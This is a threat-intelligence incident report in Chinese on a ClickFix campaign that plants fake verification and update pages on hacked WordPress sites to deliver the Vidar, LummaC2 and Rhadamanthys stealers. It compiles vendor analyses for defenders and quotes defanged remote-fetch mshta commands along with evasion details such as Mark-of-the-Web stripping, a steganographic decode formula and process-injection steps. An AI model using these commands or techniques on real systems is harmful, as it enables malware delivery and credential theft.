# [事件] 被黑 WordPress 站点与假验证页诱导粘贴执行植入 Vidar 窃密器

* **攻击类型**：ClickFix 命令诱导（被入侵 WordPress 网站注入假 Cloudflare 人机验证页 / 全屏假 Windows Update 页 + 剪贴板写入 `mshta`/PowerShell 指令 + 多级 HTA/Go/.NET PNG 像素隐写加载 Vidar、LummaC2 与 Rhadamanthys 窃密器）
* **活跃时间与地区**：2025年10月—2026年5月（Huntress 监测于 2025年10月至11月19日；Malwarebytes 披露于 2026年3月；澳大利亚网络安全中心 ACSC 监测自 2026年初起持续针对澳大利亚基础设施，通告发布于 2026年5月/12月） · 澳大利亚、美国、英国、意大利、法国、巴西及全球 Windows 终端。定量指标：在 2025年11月13日国际执法行动“Operation Endgame”打击 Rhadamanthys 基础设施后，截至 11月19日仍有多个集群域名持续托管对应诱骗页面；Malwarebytes 观测到横跨意大利、法国、美国、英国、巴西等国的大量合法网站被攻陷植入假 CAPTCHA；ACSC 确认该行动广泛波及澳大利亚本土合法企业 WordPress 站点并针对澳洲多行业基础设施投递 Vidar 窃密器。
* **涉事软件与样本**：
  * **恶意家族**：`Vidar Stealer`（Windows 窃密器，由 Go 语言加载器内存解密执行）、`LummaC2`（经 Donut Shellcode 打包）、`Rhadamanthys Stealer`。
  * **WordPress 恶意注入与假 CAPTCHA 基础设施（Malwarebytes / ACSC）**：注入域名 `cdnwoopress[.]com`、`woopresscdn[.]com`、`walwood[.]be`；被黑站点后端植入文件 `wp-cache-manager.php`（API 端点 `/api/plugin`、`/api/get_payload`、`/api/inject?domain=...`）；MSI 落地文件名示例 `cleankises.msi`（路径 `C:\Users\user\AppData\Local\EdgeAgent\WebCore\cleankises.msi`）、`lboomy.msi`（下载自 `.../c5bf39bfea.msi`）及 `.../474a2b77/5ef46f21e2.msi`（含 MSI CustomAction `ConfigureNetFx`）。
  * **Vidar 死信箱（Dead Drop Resolver）C2**：`telegram[.]me/dikkh0k`、`telegram[.]me/pr55ii`、`steamcommunity[.]com/profiles/76561198742377525`、`steamcommunity[.]com/profiles/76561198735736086`。
  * **伴生图片隐写与假更新集群（Huntress）**：
    * *Robot Check → LummaC2 集群*：`1e442295.consent-verify.pages[.]dev`、`5df43170.consent-verify.pages[.]dev`、`3b4ce6c9.consent-verify.pages[.]dev`、`6b04000.consent-verify.pages[.]dev`、`f6b04000.consent-verify.pages[.]dev`、`3e6eb645.consent-verify.pages[.]dev`、`d9e71335.consent-verify.pages[.]dev`；一阶段 `mshta` 十六进制 IP 载荷 `hXXp://81.0x5a.29[.]64/ebc/rps.gz`（即 `81.90.29[.]64`）；二阶段 PowerShell `hXXp://corezea[.]com/ebc`；.NET 清单资源 `cd8302542f494f4d8fbcb2d21425b316`；LummaC2 C2：`hypudyk[.]shop`、`squatje[.]su/asdasd`、`bendavo[.]su/asdsa`、`conxmsw[.]su/vcsf`、`narroxp[.]su/rewd`、`squeaue[.]su/qwe`、`ozonelf[.]su/asd`、`exposqw[.]su/casc`、`vicareu[.]su/bcdf`。
    * *假 Windows Update → Rhadamanthys 集群 1 & 2*：诱饵域 `xmcniiadpwqw[.]site`、`xcvcxoipoeww[.]site`（`192.124.176[.]103`）、`xoiiasdpsdoasdpojas[.]com`、`xpoalswwkjddsljsy[.]com`、`galaxyswapper[.]pro`、`cmevents[.]live`、`cmevents[.]pro`、`cosmicpharma-bd[.]com`、`groupewadesecurity[.]com`、`sportsstories[.]gr`、`virhtechgmbh[.]com`；一阶段 URL：`hXXp://141.0x62.80[.]175/tick.odd`、`/gpsc.dat`、`/ercx.dat`、`/rtdx.dat`、`/one.dat`、`/very.dat`（`141.98.80[.]175`）及 `hXXtp://94.74.164[.]136/fifx.odd`；二阶段域：`securitysettings[.]live`、`xoiiasdpsdoasdpojas[.]com`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：攻陷合法 WordPress 站点与流量过滤 / 假验证页覆盖

* **行为序列与强迫交互**：
  1. **WordPress 后台植入恶意插件脚本（Malwarebytes / ACSC 案例）**：攻击者利用 WordPress 漏洞入侵大量澳大利亚、欧美及南美合法企业网站，在站点内写入持久化文件 `wp-cache-manager.php`（若不存在则向远程 `/api/plugin` 拉取内容）；该后端木马每小时上报一次包含域名、站点 URL、WordPress 版本与运行状态的心跳。
  2. **按 User-Agent 精准过滤 Windows 桌面访客**：当正常用户访问被黑网站时，WordPress 的 `template_redirect` 钩子解析访客 `User-Agent`，仅针对 Windows 桌面浏览器向远程 `/api/inject?domain=...` 发起请求，并将返回的恶意 HTML/iframe（托管于 `cdnwoopress[.]com` 或 `woopresscdn[.]com`）直接替换原合法网页内容。
  3. **假人机验证与全屏假系统更新双模呈现**：
     * **假 Cloudflare 验证模式（Malwarebytes / ACSC / Huntress）**：页面渲染高仿 Cloudflare 的人机安全校验窗或通用机器人检测页，阻断访客浏览原网站内容。
     * **全屏假 Windows Update 模式（Huntress 观测新变体）**：浏览器自动切换至全屏模式，渲染高度逼真的蓝色 Windows 更新界面与动态进度动画，待“更新”结束时诱导用户执行修复/完成指令。
* **真实诱骗原话 / 界面文案**：

> **【假 Cloudflare 验证框与全屏 Windows 更新界面原话（ACSC / Malwarebytes / Huntress）】**
> * 假 Cloudflare 复选框文本（ACSC）：`"Verify you are human"`（“验证您是真人”）
> * 假 Windows 更新动画文案（Huntress）：`"Working on updates"`（“正在处理更新”）
> * **【原文转述话术（Malwarebytes 报告日文转述）】**：被黑 WordPress 网站渲染仿冒 Cloudflare 的验证界面，向访问者展示「人間であることを確認してください」（“请确认您是人类”）提示并指示复制执行验证命令。

#### 阶段 2：点击交互与 Blob URL 动态解密剪贴板投毒

* **行为序列与强迫交互**：
  1. **静态隐藏 + Blob URL 运行时注入（Huntress 逆向还原）**：为绕过静态字符串检测，部分诱饵网页将二阶段 JS 代码异或加密存放在变量 `ENC` 中，通过 `hexToKey()`、`b64ToUint8Array()`、`xorDecode()`、`uint8ToUtf8()` 在内存中解密明文脚本，再利用 `new Blob([code])` 与 `URL.createObjectURL(blob)` 生成 `blob:` 内存脚本 URL 动态插入 `<head>` 执行，加载完成后立即调用 `URL.revokeObjectURL(blobUrl)` 销毁痕迹；假 Windows Update 源码中则内置 `sendStat()` 函数向 `/r-pannel/stats.php` 发送 POST 点击遥测且保留俄语注释。
  2. **点击复选框静默写入命令并弹出指引**：当受害者在假 Cloudflare 页面勾选 `"Verify you are human"`（或等待假更新动画结束）后，脚本从 `/api/get_payload` 获取载荷或直接调用 `navigator.clipboard.writeText()` 将 `mshta` 或混淆 PowerShell 命令写入系统剪贴板，同时弹出提示窗口诱导用户按 `Win + R` 打开运行框、`Ctrl + V` 粘贴并回车（ACSC 亦观测到诱导用户以管理员权限手动执行复制的 PowerShell 命令）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（ACSC / Huntress）】**：
> * ACSC 通告描述：一旦用户勾选 `"Verify you are human"` 复选框，页面即弹出提示框，指导用户以管理员权限手动粘贴并执行已被写入剪贴板的指令。
> * Huntress 报告描述：无论“人机验证”还是全屏“Windows 更新”收尾页面，均引导用户按下 `Win+R` 打开运行框、使用 `CTRL+V` 粘贴并运行剪贴板中自动复制的命令（如 `mshta https://{compromised website}/challenge/cf` 或十六进制编码 IP 载荷 `mshta hXXp://81.0x5a.29[.]64/ebc/rps.gz`）。

#### 阶段 3：`mshta` 隐身拉取多通道下载器与 MSI 载荷

* **行为序列与强迫交互**：
  1. **HTA 隐身与环境门控（Malwarebytes 案例）**：受害者在运行框粘贴执行 `mshta https://{compromised website}/challenge/cf` 后，恶意 HTA 脚本首先将自身窗口缩放至 `0×0` 并移出屏幕可视区域实现“无窗口”运行，检查 `document.location.href` 须以 `http` 开头否则直接退出；随后通过随机密钥异或解密字符串，利用 WMI 查询主机已安装的杀毒软件，并在 `\AppData\Local` 下创建随机隐藏工作目录（如 `C:\Users\user\AppData\Local\EdgeAgent\WebCore\`）。
  2. **三路兜底下载 MSI 与体积校验**：从恶意 HTA 源码可见，脚本按顺序尝试三种方式下载远程 MSI（如 `cleankises.msi` / `lboomy.msi`）：① 调用 `C:\Windows\System32\curl.exe -s -L -o ...`；② 调用 `WinHttpRequest`（设置 `setOption(2, 13056)` 忽略证书错误）配合 `ADODB.Stream` 写盘；③ 调用 PowerShell 下载。每次下载后均校验文件存在且大小必须大于 `102,400` 字节（100 KB）方判定有效，并清除 `:Zone.Identifier` 备用数据流（Mark of the Web）以绕过系统信任警告，最后以 `/qn` 静默参数执行 `msiexec.exe /i`。
  3. **十六进制 IP 规避拉取混淆 PowerShell（Huntress 案例）**：`mshta.exe` 访问第二八位组采用十六进制编码的 IP URL（如 `hXXp://81.0x5a.29[.]64/ebc/rps.gz` 或 `141.0x62.80[.]175/very.dat`）在内存执行 JScript，继而从 `corezea[.]com` 或 `securitysettings[.]live` 拉取掺杂大量垃圾代码的 PowerShell 加载器。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（命令执行后窗口已缩小至 `0×0` 移出屏幕或全程内存加载）。

![阶段 3 实景（报告原图）：Malwarebytes 捕获的恶意 HTA 载荷脚本源码，展示 curl / WinHttpRequest+ADODB.Stream / PowerShell 三级兜底下载 MSI 并校验体积大于 102400 字节的逻辑](../assets/report_screenshots/p4_cf/www-malwarebytes-com-85506c55d9_4a2c6294.png)

#### 阶段 4：Go 加载器 / PNG 像素隐写内存解码与 Vidar / LummaC2 / Rhadamanthys 窃密

* **行为序列与强迫交互**：
  1. **MSI CustomAction 触发 Go 加载器植入 Vidar（Malwarebytes / ACSC 案例）**：`cleankises.msi` 通过定义自定义操作 `ConfigureNetFx` 启动 Go 语言编写的恶意加载器；加载器内置 `CheckRemoteDebuggerPresent`、`IsDebuggerPresent`、`QueryPerformanceCounter` 与 `GetTickCount` 反调试/计时检测，通过后在内存中直接解密并加载 `Vidar Stealer`。初始可执行文件随后执行自删除，完全驻留内存逃避取证。
  2. **Telegram / Steam 死信箱寻址与全量窃密**：Vidar 通过访问公开服务上的死信箱（Dead Drop Resolver，包括 Telegram 账号 `dikkh0k`、`pr55ii` 与 Steam 个人资料页）动态解析真实 C2 地址，随后通过 HTTP/S POST 回传窃取的浏览器账号密码、会话 Cookie 与认证令牌、自动填充及支付卡信息、加密货币钱包及本地敏感文件。
  3. **.NET PNG 像素级隐写与 Donut 注入（Huntress 案例）**：PowerShell 加载器经按位异或解密并反射加载三阶段 .NET 程序集；该程序集空跑 10,000 个无用跳转函数干扰分析后，用硬编码 AES 密钥/IV 从清单资源 `cd8302542f494f4d8fbcb2d21425b316` 解密出一张 PNG 图片，再按自定义隐写算法遍历像素 `R` 通道解出 Donut Shellcode，动态编译四阶段 C# 注入器将 `LummaC2` 或 `Rhadamanthys` 注入 `explorer.exe` 实施窃密。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **被入侵 WordPress 站点服务端代码（Malwarebytes 披露配置文件泄露）**：
  * 恶意注入脚本在站点根目录写入 `wp-cache-manager.php`，内容自远程 `/api/plugin` 动态拉取；每隔 1 小时定时上报站点域名、URL、WordPress 版本与存活状态；在 `template_redirect` 阶段筛选 Windows 桌面端 `User-Agent` 并请求 `/api/inject?domain=...` 全量替换原网页输出。
* **HTA 脚本隐蔽执行与三路容错下载（Malwarebytes 图 2 实拍源码）**：
  * 混淆器使用自定义整型数组异或解码函数 `oqvhdc(...)` 还原 Win32/COM 类名与命令行；先将窗体置为 `0×0` 移出屏幕并检测 `document.location.href` 协议前缀，随后依次尝试 `curl`、`WinHttpRequest`（忽略 SSL 校验标志 `setOption(2, 13056)`）+ `ADODB.Stream` 及 PowerShell 下载 MSI，且强制校验文件体积 `Size > 102400` 字节后剔除 `:Zone.Identifier` 流。
* **.NET PNG 像素通道隐写与动态注入逆向（Huntress 逆向报告）**：
  * **10,000 层跳板混淆**：入口函数 `drkdbVkywZ()` 连续调用 10,000 个空函数后才转入实际加载逻辑；全部配置串、C# 注入源码与目标图片均经过 Base64 + AES 加密（示例样本密钥 `909cdc682e43492e`、IV `01fe83e20bbe47f2`）。
  * **像素 `R` 通道隐写解码**：通过 `LockBits()` 锁定 `System.Drawing.Bitmap` 内存区域获取 BGRA 像素矩阵，按图像 `Stride` 对齐跨度逐行逐列定位每像素 `+2` 偏移的红色通道字节 `red`，执行 `(255 - red) ^ 114` 还原被 Donut 打包的原始 Shellcode。
  * **运行时动态编译注入**：解密内置四阶段 C# 源码并在内存中编译为 .NET 程序集反射调用，封装别名函数 `ProccEx`（`CreateProcessA` 挂起创建 `explorer.exe`）、`AllocEx`（`VirtualAllocEx` 分配 `PAGE_EXECUTE_READWRITE` 内存）、`Mem`（`WriteProcessMemory`）、`Creater`（`CreateRemoteThread`）及 `WaitForSingleObject` / `TerminateProcess` 完成跨进程注入。
* **假更新页面俄语源码与十六进制 IP 特征（Huntress）**：
  * 假 Windows Update 页面未混淆源码内含俄语开发者注释，且点击统计函数 `sendStat()` 固定向 `/r-pannel/stats.php` 发送 POST 请求；`mshta` URL 普遍采用第二八位组十六进制编码的 IPv4（如 `81.0x5a.29[.]64`、`141.0x62.80[.]175`）绕过常规 IP 正则匹配。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Hacked sites deliver Vidar infostealer to Windows users - Malwarebytes](https://www.malwarebytes.com/ja/blog/threat-intel/2026/03/hacked-sites-deliver-vidar-infostealer-to-windows-users)
  * [ClickFix distributing Vidar Stealer via WordPress targeting Australian infrastructure - ACSC](https://www.cyber.gov.au/advisory/clickfix-distributing-vidar-stealer-via-wordpress-targeting-australian-infrastructure)
  * [ClickFix Gets Creative: Malware Buried in Images - Huntress](https://www.huntress.com/blog/clickfix-malware-buried-in-images)
